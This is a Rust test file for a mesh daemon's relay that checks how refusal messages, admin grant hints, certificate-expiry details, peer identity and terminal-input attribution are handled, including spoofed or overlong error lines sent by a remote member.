    }

    /// A line over 64 KiB passes byte for byte without being held, and the
    /// lines around it are still checked.
    #[tokio::test]
    async fn given_a_long_answer_should_pass_it_through_and_check_the_next_line() {
        // Nested keys and values that would be a refusal at the top level.
        let long = format!(
            r#"{{"type":"conversation_items","agent_id":"ag-1","items":[{{"type":"error","type":"x","text":"{}\"}}{{"}}]}}"#,
            "a".repeat(300 * 1024)
        );
        let sent = format!(
            "{{\"type\":\"ok\"}}\n{long}\n{}\n",
            r#"{"type":"error","code":"not_granted","message":"m","detail":{"grant_hint":"x"}}"#
        );
        let out = relayed(|| side("input", false), &sent).await;
        assert!(out.starts_with(&format!("{{\"type\":\"ok\"}}\n{long}\n")));
        let refusal = &lines(&out)[2];
        assert_eq!(refusal["detail"]["member_id"], "m-target");
        assert!(refusal["detail"].get("grant_hint").is_none(), "{refusal}");
    }

    /// C43 for a line too long to complete: one a client could read as an
    /// error never ends, wherever its tag is and however it is spelled.
    #[tokio::test]
    async fn given_a_long_refusal_should_cut_it_before_its_end() {
        let pad = "a".repeat(100 * 1024);
        for long in [
            format!(r#"{{"type":"error","code":"not_granted","message":"{pad}"}}"#),
            format!(r#"{{"message":"{pad}","type":"error"}}"#),
            format!(r#"{{"message":"{pad}","typ\u0065":"\u0065rror"}}"#),
            format!(r#"{{"type":"output","data":"{pad}","type":"error"}}"#),
            format!(r#"{{"type":"output","data":"{pad}"}}{{"type":"error"}}"#),
            format!(r#"["{pad}"]"#),
        ] {
            let sent = format!("{long}\n{{\"type\":\"ok\"}}\n");
            let out = relayed(|| side("input", true), &sent).await;
            assert!(!out.contains('\n'), "{}", &out[out.len() - 80..]);
            assert!(out.len() < long.len());
            assert!(!out.starts_with(r#"{"type":"error""#));
        }
    }

    /// A well-formed project ID from the member stays, and an admin's hint
    /// names it.
    #[tokio::test]
    async fn given_a_project_id_should_keep_only_a_well_formed_one() {
        let sent = format!(
            "{{\"type\":\"error\",\"code\":\"not_granted\",\"message\":\"m\",\"detail\":{{\"op\":\"input\",\"project_id\":\"{PROJECT}\"}}}}"
        );
        let out = relayed(|| side("attach", true), &sent).await;
        let line = &lines(&out)[0];
        assert_eq!(line["detail"]["project_id"], PROJECT);
        assert_eq!(
            line["detail"]["grant_hint"],
            format!("pu mesh grant --from m-admin --to m-target --ops input --projects {PROJECT}")
        );
        // No newline was sent, and none is added.
        assert!(!out.ends_with('\n'));
    }

    fn refused(detail: &Detail, code: &str, sent: Option<ErrorDetail>) -> ErrorDetail {
        match detail.fill(Response::Error {
            code: code.into(),
            message: "m".into(),
            detail: sent.map(Box::new),
        }) {
            Response::Error {
                detail: Some(detail),
                ..
            } => *detail,
            other => panic!("{other:?}"),
        }
    }

    fn side(op: &str, admin: bool) -> Detail {
        Detail {
            needs_roles: false,
            op: op.into(),
            member_id: "m-target".into(),
            name: "Target".into(),
            admin_me: admin.then(|| "m-admin".into()),
        }
    }

    #[test]
    fn given_an_admin_should_hint_the_grant_that_allows_the_operation() {
        let target = ErrorDetail {
            op: Some("input".into()),
            member_id: Some("m-target".into()),
            project_id: Some(PROJECT.into()),
            ..ErrorDetail::default()
        };
        let detail = refused(&side("input", true), "not_granted", Some(target));
        assert_eq!(
            detail.grant_hint.as_deref(),
            Some(&*format!(
                "pu mesh grant --from m-admin --to m-target --ops input --projects {PROJECT}"
            ))
        );
    }

    #[test]
    fn given_a_computer_without_the_root_key_should_never_hint() {
        // Not even a hint the member sent.
        let sent = ErrorDetail {
            grant_hint: Some("pu mesh grant --ops everything".into()),
            ..ErrorDetail::default()
        };
        let detail = refused(&side("input", false), "not_granted", Some(sent));
        assert_eq!(detail.grant_hint, None);
        assert_eq!(detail.op.as_deref(), Some("input"));
        assert_eq!(detail.member_id.as_deref(), Some("m-target"));
    }

    /// Ruling 12: a refusal the target says no grant can fix gets no hint.
    #[test]
    fn given_a_refusal_no_grant_fixes_should_not_hint() {
        let sent = ErrorDetail {
            op: Some("input".into()),
            grantable: Some(false),
            ..ErrorDetail::default()
        };
        let detail = refused(&side("input", true), "not_granted", Some(sent));
        assert_eq!(detail.grant_hint, None);
        assert_eq!(detail.grantable, Some(false));
    }

    #[test]
    fn given_an_operation_no_grant_allows_should_not_hint() {
        let detail = refused(&side("shutdown", true), "not_granted", None);
        assert_eq!(detail.grant_hint, None);
    }

    #[test]
    fn given_a_group_operation_should_hint_its_group_name() {
        let sent = ErrorDetail {
            op: Some("projects".into()),
            project_id: Some(PROJECT.into()),
            ..ErrorDetail::default()
        };
        let detail = refused(&side("projects", true), "not_granted", Some(sent));
        // `projects` is never scoped by project (C42).
        assert_eq!(
            detail.grant_hint.as_deref(),
            Some("pu mesh grant --from m-admin --to m-target --ops projects")
        );
    }

    #[test]
    fn given_an_expired_certificate_should_say_whose() {
        // The dial or the session found the member's certificate expired.
        let here = refused(&side("status", false), "CERT_EXPIRED", None);
        assert_eq!(here.whose.as_deref(), Some("peer"));
        // The member refused this computer's certificate.
        let sent = ErrorDetail {
            whose: Some("self".into()),
            ..ErrorDetail::default()
        };
        let there = refused(&side("status", false), "CERT_EXPIRED", Some(sent));
        assert_eq!(there.whose.as_deref(), Some("self"));
    }

    #[test]
    fn given_another_error_should_leave_it_as_it_is() {
        let response = side("status", true).fill(Response::error("AGENT_NOT_FOUND", "gone"));
        assert!(matches!(response, Response::Error { detail: None, .. }));
    }

    #[test]
    fn given_a_socket_health_from_another_machine_should_answer_peer_identity() {
        let detail = side("health", false);
        let line = serde_json::to_vec(&Response::HealthReport {
            pid: 1,
            uptime_seconds: 1,
            protocol_version: 1,
            projects: Vec::new(),
            agent_count: 0,
            machine_id: Some("m-other".into()),
            machine_identity_error: None,
            home_scope: None,
            daemon_version: None,
        })
        .unwrap();
        let mut sent = line.clone();
        sent.push(b'\n');
        let checked = detail.complete_line(sent.clone(), Some("m-target"));
        let response: Response = serde_json::from_slice(&checked).unwrap();
        assert!(
            matches!(&response, Response::Error { code, .. } if code == "PEER_IDENTITY"),
            "{response:?}"
        );
        assert!(checked.ends_with(b"\n"));
        // The right machine passes unchanged, and so does any other call.
        let own = String::from_utf8(sent.clone())
            .unwrap()
            .replace("m-other", "m-target");
        assert_eq!(
            detail.complete_line(own.clone().into_bytes(), Some("m-target")),
            own.into_bytes()
        );
        assert_eq!(detail.complete_line(sent.clone(), None), sent);
    }
}

/// A daemon from before roles can't read `Within`. That is no reason to send
/// the request without it, and the person is told what to do.
#[test]
fn given_a_member_too_old_for_roles_should_say_to_update_it() {
    let answer = |needs_roles, code: &str| {
        let detail = relay::Detail {
            op: "spawn".into(),
            member_id: "m-old".into(),
            name: "Laptop".into(),
            admin_me: None,
            needs_roles,
        };
        detail.fill(Response::error(code, "unknown variant `within`"))
    };
    let old = answer(true, "PARSE_ERROR");
    assert_eq!(code(&old), Some(crate::roles::ROLE_REFUSED));
    assert!(
        matches!(&old, Response::Error { message, .. }
            if message == "the PurePoint on Laptop is too old for this: update it there"),
        "{old:?}"
    );
    assert_eq!(code(&answer(false, "PARSE_ERROR")), Some("PARSE_ERROR"));
    assert_eq!(code(&answer(true, "NOT_FOUND")), Some("NOT_FOUND"));
}

/// Only what speaks for the person needs a confirmed computer (HAND-5.12): an
/// agent without a role starts others on one that knows nothing of its own.
#[tokio::test]
async fn given_an_agent_without_a_role_should_start_others_on_a_computer_that_did_not_confirm_its_own()
 {
    let a = MeshComputer::create_read_only();
    let b = MeshComputer::join(&a, "b");
    a.grant(&b, &["spawn"]);
    let listener = Listener::start(
        a.engine.clone(),
        ListenConfig {
            port: 0,
            hosts: Some(vec![IpAddr::V4(Ipv4Addr::LOCALHOST)]),
            limits: Limits::default(),
            rescan: Duration::from_secs(10),
        },
        None,
    );
    let address = listener.bound().await[0];
    b.store
        .add_peer(&a.member_id, &address.to_string())
        .unwrap();
    let dir = tempfile::tempdir().unwrap();
    let root = pu_core::canon::CanonicalPath::canonical(dir.path())
        .unwrap()
        .display()
        .to_string();
    a.engine
        .handle_request(Request::Init {
            project_root: root.clone(),
        })
        .await;
    for never_asks in [false, true] {
        a.engine.own_tools().set_never_ask(never_asks, None);
        let start = serde_json::from_value(serde_json::json!({
            "type": "spawn", "project_root": root, "agent": "terminal",
            "prompt": "", "root": true, "command": crate::test_helpers::ECHO_COMMAND,
        }))
        .unwrap();
        let agent = crate::test_helpers::agent_caller("ag-there", &root);
        let started = call_as(agent, &b.engine, &a.member_id, start).await;
        let Response::SpawnResult { agent_id, .. } = started else {
            panic!("{never_asks}: {started:?}")
        };
        a.engine
            .stop_agents_for_test(std::slice::from_ref(&agent_id))
            .await;
    }
    // Nor does the person hear of it.
    let status = a.engine.handle_request(Request::MeshStatus).await;
    let Response::MeshResult { known, tried, .. } = status else {
        panic!("{status:?}")
    };
    assert_eq!((known, tried), (Some(vec![]), vec![]));
}

/// What is typed into an open terminal takes a way of its own: it is noted too
/// who typed (HAND-5.12).
#[tokio::test]
async fn given_keys_in_an_attached_terminal_should_note_who_had_a_say_in_its_agent() {
    use tokio::io::AsyncWriteExt as _;
    let mesh = crate::test_helpers::TestMesh::new();
    let laptop = mesh.peer("laptop", &["attach", "input"]);
    let engine = Arc::new(Engine::new());
    mesh.install(&engine);
    engine.own_tools().set_never_ask(true, None);
    let dir = tempfile::tempdir().unwrap();
    let root = pu_core::canon::CanonicalPath::canonical(dir.path())
        .unwrap()
        .display()
        .to_string();
    let init = Request::Init {
        project_root: root.clone(),
    };
    engine.handle_request(init).await;
    let start = serde_json::from_value(serde_json::json!({
        "type": "spawn", "project_root": root, "agent": "terminal",
        "prompt": "", "root": true, "command": crate::test_helpers::ECHO_COMMAND,
    }));
    let person = crate::principal::Launcher::default();
    engine.note_a_start("ag-owner", &person, false).unwrap();
    let owner = crate::test_helpers::agent_caller("ag-owner", &root);
    let started = engine.handle_request_as(&owner, start.unwrap()).await;
    let Response::SpawnResult { agent_id, .. } = started else {
        panic!("{started:?}")
    };
    let Principal::Agent(owner) = owner else {
        unreachable!()
    };

    let (server, client) = pair().await;
    let (read, mut write) = server.into_conn();
    let (client_read, mut client_write) = client.into_conn();
    let attach = Request::Attach {
        agent_id: agent_id.clone(),
        replay: None,
        client_id: None,
    };
    let serving = engine.clone();
    let dispatch = tokio::spawn(async move {
        let line = serde_json::to_string(&attach).unwrap();
        IpcServer::dispatch_request_as(
            &line,
            &mut BufReader::new(read),
            &mut Vec::new(),
            &mut write,
            &serving,
            &Notify::new(),
            &laptop,
        )
        .await
    });
    let mut ready = String::new();
    let mut client_read = BufReader::new(client_read);
    client_read.read_line(&mut ready).await.unwrap();
    assert!(ready.contains("attach_ready"), "{ready}");
    // To look on is to say nothing.
    assert!(engine.stands_in(&owner).unwrap());
    let typed = Request::Input {
        agent_id: agent_id.clone(),
        data: b"x".to_vec(),
        submit: false,
        cancel_on_disconnect: false,
    };
    let typed = serde_json::to_string(&typed).unwrap() + "\n";
    client_write.write_all(typed.as_bytes()).await.unwrap();
    tokio::time::timeout(Duration::from_secs(10), async {
        while engine.stands_in(&owner).is_ok() {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("it is noted who typed");
    dispatch.abort();
    engine
        .stop_agents_for_test(std::slice::from_ref(&agent_id))
        .await;
}
